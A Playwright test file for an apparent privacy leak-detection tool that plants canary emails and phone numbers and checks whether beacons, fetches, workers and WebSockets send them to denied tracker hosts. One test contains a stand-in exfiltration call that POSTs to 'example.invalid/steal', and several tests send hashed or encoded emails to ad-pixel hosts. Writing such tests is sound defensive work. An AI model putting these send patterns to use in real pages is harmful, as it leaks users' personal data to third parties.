import { createHash } from 'node:crypto';
import { APP_HOST } from '@canary-leak-gate/demo';
import type { Received } from '@canary-leak-gate/demo';
import {
  CaptureIncompleteError,
  exitCodeOfError,
  expect,
  isLoopbackHost,
  judge,
  loadDefaultPolicy,
  test,
  toAnnotations,
  toFindingsJson,
  toJobSummary,
  validateFindings,
} from '../src';

const sha = (b: Uint8Array | Buffer | string) => createHash('sha256').update(b).digest('hex');

test.describe.configure({ mode: 'serial' });

/** A fresh capture with the form page loaded, so sends are same-site with a known origin. */
async function opened(canary: Parameters<Parameters<typeof test>[2]>[0]['canary'], route = true) {
  const cap = await canary.open({ route });
  await cap.page.goto(`http://${APP_HOST}:${canary.demo.port}/`);
  return cap;
}

const base = (demo: { port: number }, host: string) => `http://${host}:${demo.port}`;

test('captures a Blob beacon body that postData() misses (read from the routed request event)', async ({
  canary,
}) => {
  const { page, finish } = await opened(canary);
  const url = `${base(canary.demo, 'pixel.adco.localhost')}/tr`;
  await page.evaluate((u) => {
    navigator.sendBeacon(u, new Blob(['{"em":"blob-body-1"}'], { type: 'application/json' }));
  }, url);
  const { captured, received } = await finish();
  const req = captured.find((r) => r.host === 'pixel.adco.localhost' && r.method === 'POST');
  expect(req?.bodyText).toBe('{"em":"blob-body-1"}');
  expect(req?.initiator).toBe('beacon');
  expect(received).toHaveLength(1);
  expect(req?.bodySha256).toBe(received[0]!.bodySha256);
});

test('captured bodyBytes for a non-UTF-8 ArrayBuffer body equal what the sink received (SHA-256)', async ({
  canary,
}) => {
  const { page, finish } = await opened(canary);
  const url = `${base(canary.demo, 'replay.sessioncam.localhost')}/ingest`;
  await page.evaluate(async (u) => {
    const bytes = new Uint8Array(256).map((_, i) => 255 - i);
    await fetch(u, { method: 'POST', body: bytes.buffer });
  }, url);
  const { captured, received } = await finish();
  const req = captured.find((r) => r.host === 'replay.sessioncam.localhost')!;
  expect(req.bodyText).toBeUndefined();
  expect(req.bodyBytes).toHaveLength(256);
  expect(sha(req.bodyBytes!)).toBe(received[0]!.bodySha256);
});

test('captures fetch keepalive and XHR bodies', async ({ canary }) => {
  const { page, finish } = await opened(canary);
  const url = `${base(canary.demo, 'analytics.metricly.localhost')}/collect`;
  await page.evaluate(async (u) => {
    await fetch(u, { method: 'POST', body: 'keepalive-body', keepalive: true });
    await new Promise<void>((done) => {
      const x = new XMLHttpRequest();
      x.open('POST', u);
      x.onloadend = () => done();
      x.send('xhr-body');
    });
  }, url);
  const { captured, received } = await finish();
  const bodies = captured.filter((r) => r.method === 'POST').map((r) => r.bodyText);
  expect(bodies).toEqual(expect.arrayContaining(['keepalive-body', 'xhr-body']));
  expect(received).toHaveLength(2);
});

test("captures a dedicated Web Worker's Blob send with its body", async ({ canary }) => {
  const { page, finish } = await opened(canary);
  const url = `${base(canary.demo, 'errors.bugtrail.localhost')}/api/store`;
  await page.evaluate(async (u) => {
    const code = `fetch(${JSON.stringify(u)}, {method:'POST', body:new Blob(['worker-blob-body'])}).then(()=>postMessage(1))`;
    const w = new Worker(URL.createObjectURL(new Blob([code])));
    await new Promise((done) => (w.onmessage = done));
  }, url);
  const { captured, received } = await finish();
  expect(captured.find((r) => r.host === 'errors.bugtrail.localhost')?.bodyText).toBe(
    'worker-blob-body',
  );
  expect(received).toHaveLength(1);
});

test('an XHR with a ReadableStream body is captured as the literal text the browser sent', async ({
  canary,
}) => {
  const { page, finish } = await opened(canary);
  const url = `${base(canary.demo, 'analytics.metricly.localhost')}/collect`;
  await page.evaluate(
    (u) =>
      new Promise<void>((done) => {
        const x = new XMLHttpRequest();
        x.open('POST', u);
        x.onloadend = () => done();
        x.send(new ReadableStream() as unknown as XMLHttpRequestBodyInit);
      }),
    url,
  );
  const { captured, received } = await finish();
  expect(captured.find((r) => r.method === 'POST')?.bodyText).toBe('[object ReadableStream]');
  expect(received).toHaveLength(1);
});

test("a send made by the flow's last action is in both captured and received (the 500 ms wait)", async ({
  canary,
}) => {
  const { page, finish } = await opened(canary);
  const url = `${base(canary.demo, 'pixel.adco.localhost')}/tr`;
  // not awaited by the page: the send is the very last thing the flow does
  await page.evaluate((u) => {
    navigator.sendBeacon(u, new Blob(['last-action'], { type: 'text/plain' }));
  }, url);
  const done = await finish();
  expect(done.received.map((r) => r.bodyLength)).toEqual([11]);
  expect(done.captured.some((r) => r.bodyText === 'last-action')).toBe(true);
  expect(() =>
    judge({ ...done, canaries: canary.plant(), policy: loadDefaultPolicy() }),
  ).not.toThrow();
});

test('completeness fails when the route is not installed', async ({ canary }) => {
  const { page, finish } = await opened(canary, false);
  const url = `${base(canary.demo, 'pixel.adco.localhost')}/tr`;
  await page.evaluate((u) => {
    navigator.sendBeacon(u, new Blob(['no-route-body'], { type: 'text/plain' }));
  }, url);
  const done = await finish();
  expect(() => judge({ ...done, canaries: canary.plant(), policy: loadDefaultPolicy() })).toThrow(
    /pixel\.adco\.localhost.*but was not captured/,
  );
});

test('no request leaves loopback hosts: an external request is blocked and fails the run', async ({
  canary,
}) => {
  const { page, finish } = await opened(canary);
  await page.evaluate(() =>
    fetch('http://example.invalid/steal', { method: 'POST', body: 'x' }).catch(() => 0),
  );
  const done = await finish();
  expect(done.external).toEqual(['http://example.invalid/steal']);
  expect(() => judge({ ...done, canaries: canary.plant(), policy: loadDefaultPolicy() })).toThrow(
    /not loopback/,
  );
  expect(isLoopbackHost('evil.localhost.example.com')).toBe(false);
});

test('a captured request to a host that is not loopback fails the run even if the route missed it', async ({
  canary,
}) => {
  const { finish } = await opened(canary);
  const done = await finish();
  const stray = {
    ...done.captured[0]!,
    host: 'tracker.example.com',
    url: 'https://tracker.example.com/x',
  };
  expect(() =>
    judge({
      ...done,
      captured: [...done.captured, stray],
      canaries: canary.plant(),
      policy: loadDefaultPolicy(),
    }),
  ).toThrow(/tracker\.example\.com/);
});

test('a WebSocket to a host that is not loopback is recorded and fails the run', async ({
  canary,
}) => {
  const { page, finish } = await opened(canary);
  // Playwright reports a socket at its handshake or its error, not when it is made: wait for the
  // error, because a slow DNS failure can outlast the settle time (v2-ideas.md).
  await page.evaluate(
    () =>
      new Promise<void>((failed) => {
        new WebSocket('wss://tracker.example.invalid/socket').onerror = () => failed();
      }),
  );
  const done = await finish();
  expect(done.external).toEqual(['wss://tracker.example.invalid/socket']);
  expect(() => judge({ ...done, canaries: canary.plant(), policy: loadDefaultPolicy() })).toThrow(
    /tracker\.example\.invalid/,
  );
});

/** Opens a socket, sends `frame` if there is one, and resolves once it has closed. */
function openSocket([url, frame]: [string, string?]) {
  return new Promise<void>((done, failed) => {
    const socket = new WebSocket(url);
    socket.onopen = () => (frame === undefined ? socket.close() : socket.send(frame));
    socket.onclose = () => done();
    socket.onerror = () => failed(new Error(`websocket failed: ${url}`));
  });
}

const wsUrl = (demo: { port: number }, host: string, path: string) =>
  `ws://${host}:${demo.port}${path}`;

test('a planted value in a WebSocket URL to a denied host is a violation', async ({ canary }) => {
  const canaries = canary.plant();
  const email = canaries.find((c) => c.type === 'email')!.value;
  const { page, finish } = await opened(canary);
  const url = wsUrl(canary.demo, 'pixel.adco.localhost', `/c?email=${encodeURIComponent(email)}`);
  await page.evaluate(openSocket, [url] as [string]);
  const done = await finish();
  const run = judge({ ...done, canaries, policy: loadDefaultPolicy() });
  const sockets = run.requests.filter((r) => r.url.startsWith('ws:'));
  // One connection, one record.
  expect(sockets.map((r) => r.url)).toEqual([url]);
  expect(sockets[0]).toMatchObject({
    host: 'pixel.adco.localhost',
    method: 'GET',
    headers: {},
    initiator: 'other',
  });
  expect(run.violations).toEqual([
    expect.objectContaining({
      requestId: sockets[0]!.id,
      canaryType: 'email',
      part: 'query',
      partKey: 'email',
    }),
  ]);
  const json = toFindingsJson({
    runId: 'spec',
    gitSha: 'spec',
    ciRunUrl: '',
    startedAt: new Date().toISOString(),
    browser: 'chromium',
    policy: loadDefaultPolicy(),
    canaries,
    requests: run.requests,
    violations: run.violations,
  });
  expect(validateFindings(json)).toEqual([]);
});

test('an encoded value in a WebSocket path or query is found', async ({ canary }) => {
  const canaries = canary.plant();
  const email = canaries.find((c) => c.type === 'email')!.value;
  const { page, finish } = await opened(canary);
  const host = 'pixel.adco.localhost';
  const inPath = wsUrl(canary.demo, host, `/c/${Buffer.from(email).toString('base64url')}`);
  const inQuery = wsUrl(canary.demo, host, `/c?em=${sha(email.trim().toLowerCase())}`);
  await page.evaluate(openSocket, [inPath] as [string]);
  await page.evaluate(openSocket, [inQuery] as [string]);
  const run = judge({ ...(await finish()), canaries, policy: loadDefaultPolicy() });
  const found = run.violations.map((v) => [
    run.requests.find((r) => r.id === v.requestId)!.url,
    v.part,
  ]);
  expect(found).toEqual(
    expect.arrayContaining([
      [inPath, 'path'],
      [inQuery, 'query'],
    ]),
  );
});

test('a WebSocket URL with a value to an allowed host is not a violation', async ({ canary }) => {
  const canaries = canary.plant();
  const email = canaries.find((c) => c.type === 'email')!.value;
  const { page, finish } = await opened(canary);
  const url = wsUrl(canary.demo, 'api.prequal.localhost', `/c?email=${encodeURIComponent(email)}`);
  await page.evaluate(openSocket, [url] as [string]);
  const run = judge({ ...(await finish()), canaries, policy: loadDefaultPolicy() });
  expect(run.requests.map((r) => r.url)).toContain(url);
  expect(run.violations).toEqual([]);
});

test("a dedicated Web Worker's WebSocket URL is scanned", async ({ canary }) => {
  const canaries = canary.plant();
  const email = canaries.find((c) => c.type === 'email')!.value;
  const { page, finish } = await opened(canary);
  const url = wsUrl(canary.demo, 'pixel.adco.localhost', `/w?email=${encodeURIComponent(email)}`);
  await page.evaluate(async (u) => {
    const code = `const s = new WebSocket(${JSON.stringify(u)}); s.onopen = () => s.close(); s.onclose = () => postMessage(1)`;
    const w = new Worker(URL.createObjectURL(new Blob([code])));
    await new Promise((done) => (w.onmessage = done));
  }, url);
  const run = judge({ ...(await finish()), canaries, policy: loadDefaultPolicy() });
  expect(run.requests.filter((r) => r.url === url)).toHaveLength(1);
  expect(run.violations.map((v) => v.canaryType)).toEqual(['email']);
});

test('the URL record of a WebSocket does not stand in for its frame', async ({ canary }) => {
  const { page, finish } = await opened(canary);
  const url = wsUrl(canary.demo, 'replay.sessioncam.localhost', '/ingest');
  // An empty frame has the same body hash as the URL record, so only the method keeps them apart.
  await page.evaluate(openSocket, [url, ''] as [string, string]);
  const done = await finish();
  expect(done.received.map((r) => r.method)).toEqual(['WEBSOCKET']);
  expect(() => judge({ ...done, canaries: canary.plant(), policy: loadDefaultPolicy() })).toThrow(
    /WEBSOCKET .*but was not captured/,
  );
});

test('the green flow stays on loopback hosts and has no violation', async ({ canary }) => {
  const run = await canary.runFlow('');
  expect(run.requests.length).toBeGreaterThan(0);
  expect(run.requests.every((r) => isLoopbackHost(r.host))).toBe(true);
  expect(run.violations).toEqual([]);
});

test('a leak entry is found and is a violation', async ({ canary }) => {
  const run = await canary.runFlow('leak-adpixel-google-hashed-email');
  expect(run.violations.length).toBeGreaterThan(0);
  expect(run.violations[0]!.canaryType).toBe('email');
});

test('a captured leak run is reported as valid findings JSON, summary and annotations', async ({
  canary,
}) => {
  const canaries = canary.plant();
  const run = await canary.runFlow('leak-adpixel-google-hashed-email', canaries);
  const json = toFindingsJson({
    runId: 'spec',
    gitSha: 'spec',
    ciRunUrl: 'spec',
    startedAt: new Date().toISOString(),
    browser: 'chromium',
    policy: loadDefaultPolicy(),
    canaries,
    requests: run.requests,
    violations: run.violations,
  });
  expect(validateFindings(json)).toEqual([]);
  expect(toJobSummary(json)).toContain('| pixel.adco.localhost | email |');
  expect(toAnnotations(json)[0]).toContain('::error title=pixel.adco.localhost email ');
});

test('a body of 1 MiB plus 10 bytes with the canary in the last 10 bytes exits 3, not 0', async ({
  canary,
}) => {
  const canaries = canary.plant();
  const tail = canaries.find((c) => c.type === 'phone')!.value.slice(-10);
  const { page, finish } = await opened(canary);
  const url = `${base(canary.demo, 'api.prequal.localhost')}/api/applicant`;
  await page.evaluate(
    async ([u, t]) => {
      await fetch(u!, { method: 'POST', body: 'x'.repeat(1024 * 1024) + t });
    },
    [url, tail],
  );
  const done = await finish();
  let err: unknown;
  try {
    judge({ ...done, canaries, policy: loadDefaultPolicy() });
  } catch (e) {
    err = e;
  }
  expect(err).toBeInstanceOf(CaptureIncompleteError);
  expect((err as Error).message).toMatch(/over 1 MiB/);
  expect(exitCodeOfError(err)).toBe(3);
});

test('x-demo-dropped other than 0 exits 3', async ({ canary }) => {
  const { page, finish } = await opened(canary);
  const url = `${base(canary.demo, 'pixel.adco.localhost')}/tr`;
  await page.evaluate(async (u) => {
    await fetch(u, { method: 'POST', body: new Uint8Array(9 * 1024 * 1024) }).catch(() => 0);
  }, url);
  const done = await finish();
  expect(done.dropped).toBe(1);
  expect(() => judge({ ...done, canaries: canary.plant(), policy: loadDefaultPolicy() })).toThrow(
    /x-demo-dropped/,
  );
});

test("an ordinary uncaptured send on an exempt entry's host still fails completeness", async ({
  canary,
}) => {
  const wsId = 'blind-websocket-frame-postal';
  const run = await canary.runFlow(wsId); // the frame is exempt and the run passes
  const stray: Received = {
    host: run.received[0]!.host,
    method: 'POST',
    url: `http://${run.received[0]!.host}:${canary.demo.port}/stray`,
    bodySha256: sha(''),
    bodyLength: 0,
    bodyBase64: '',
    headers: {},
  };
  expect(() =>
    judge({
      captured: run.requests,
      received: [...run.received, stray],
      dropped: 0,
      canaries: canary.plant(),
      policy: loadDefaultPolicy(),
      entryId: wsId,
    }),
  ).toThrow(/stray/);
});

for (const via of ['serverForward', 'webSocket', 'fetchLater'] as const) {
  test(`the declared ${via} send plays and the run passes (live; the matcher is unit-tested)`, async ({
    canary,
  }) => {
    const { loadCatalogue } = await import('@canary-leak-gate/demo');
    const entry = loadCatalogue().find((e) => e.via === via)!;
    const run = await canary.runFlow(entry.id);
    expect(run.results[0]?.status, JSON.stringify(run.results)).toMatch(/sent|unsupported/);
    const onHost = run.received.filter((r) => r.host === entry.expectedHost);
    if (via === 'fetchLater') {
      // Measured under this fixture (Chromium 160): the page queues the send but the sink gets
      // nothing, so Task 10 reads it as not exercised. The exemption itself is covered by the
      // unit test with a synthetic record; a live fetchLater record is exempt if it ever arrives.
      test.info().annotations.push({ type: 'fetchLater routed', description: `${onHost.length}` });
      // Pinned at the measured 0: if a fetchLater record ever reaches the sink, the run must still
      // pass (it is exempt) and this line is the cue to move the assertion to 1.
      expect(onHost).toHaveLength(0);
    } else {
      expect(onHost).toHaveLength(1);
    }
  });
}
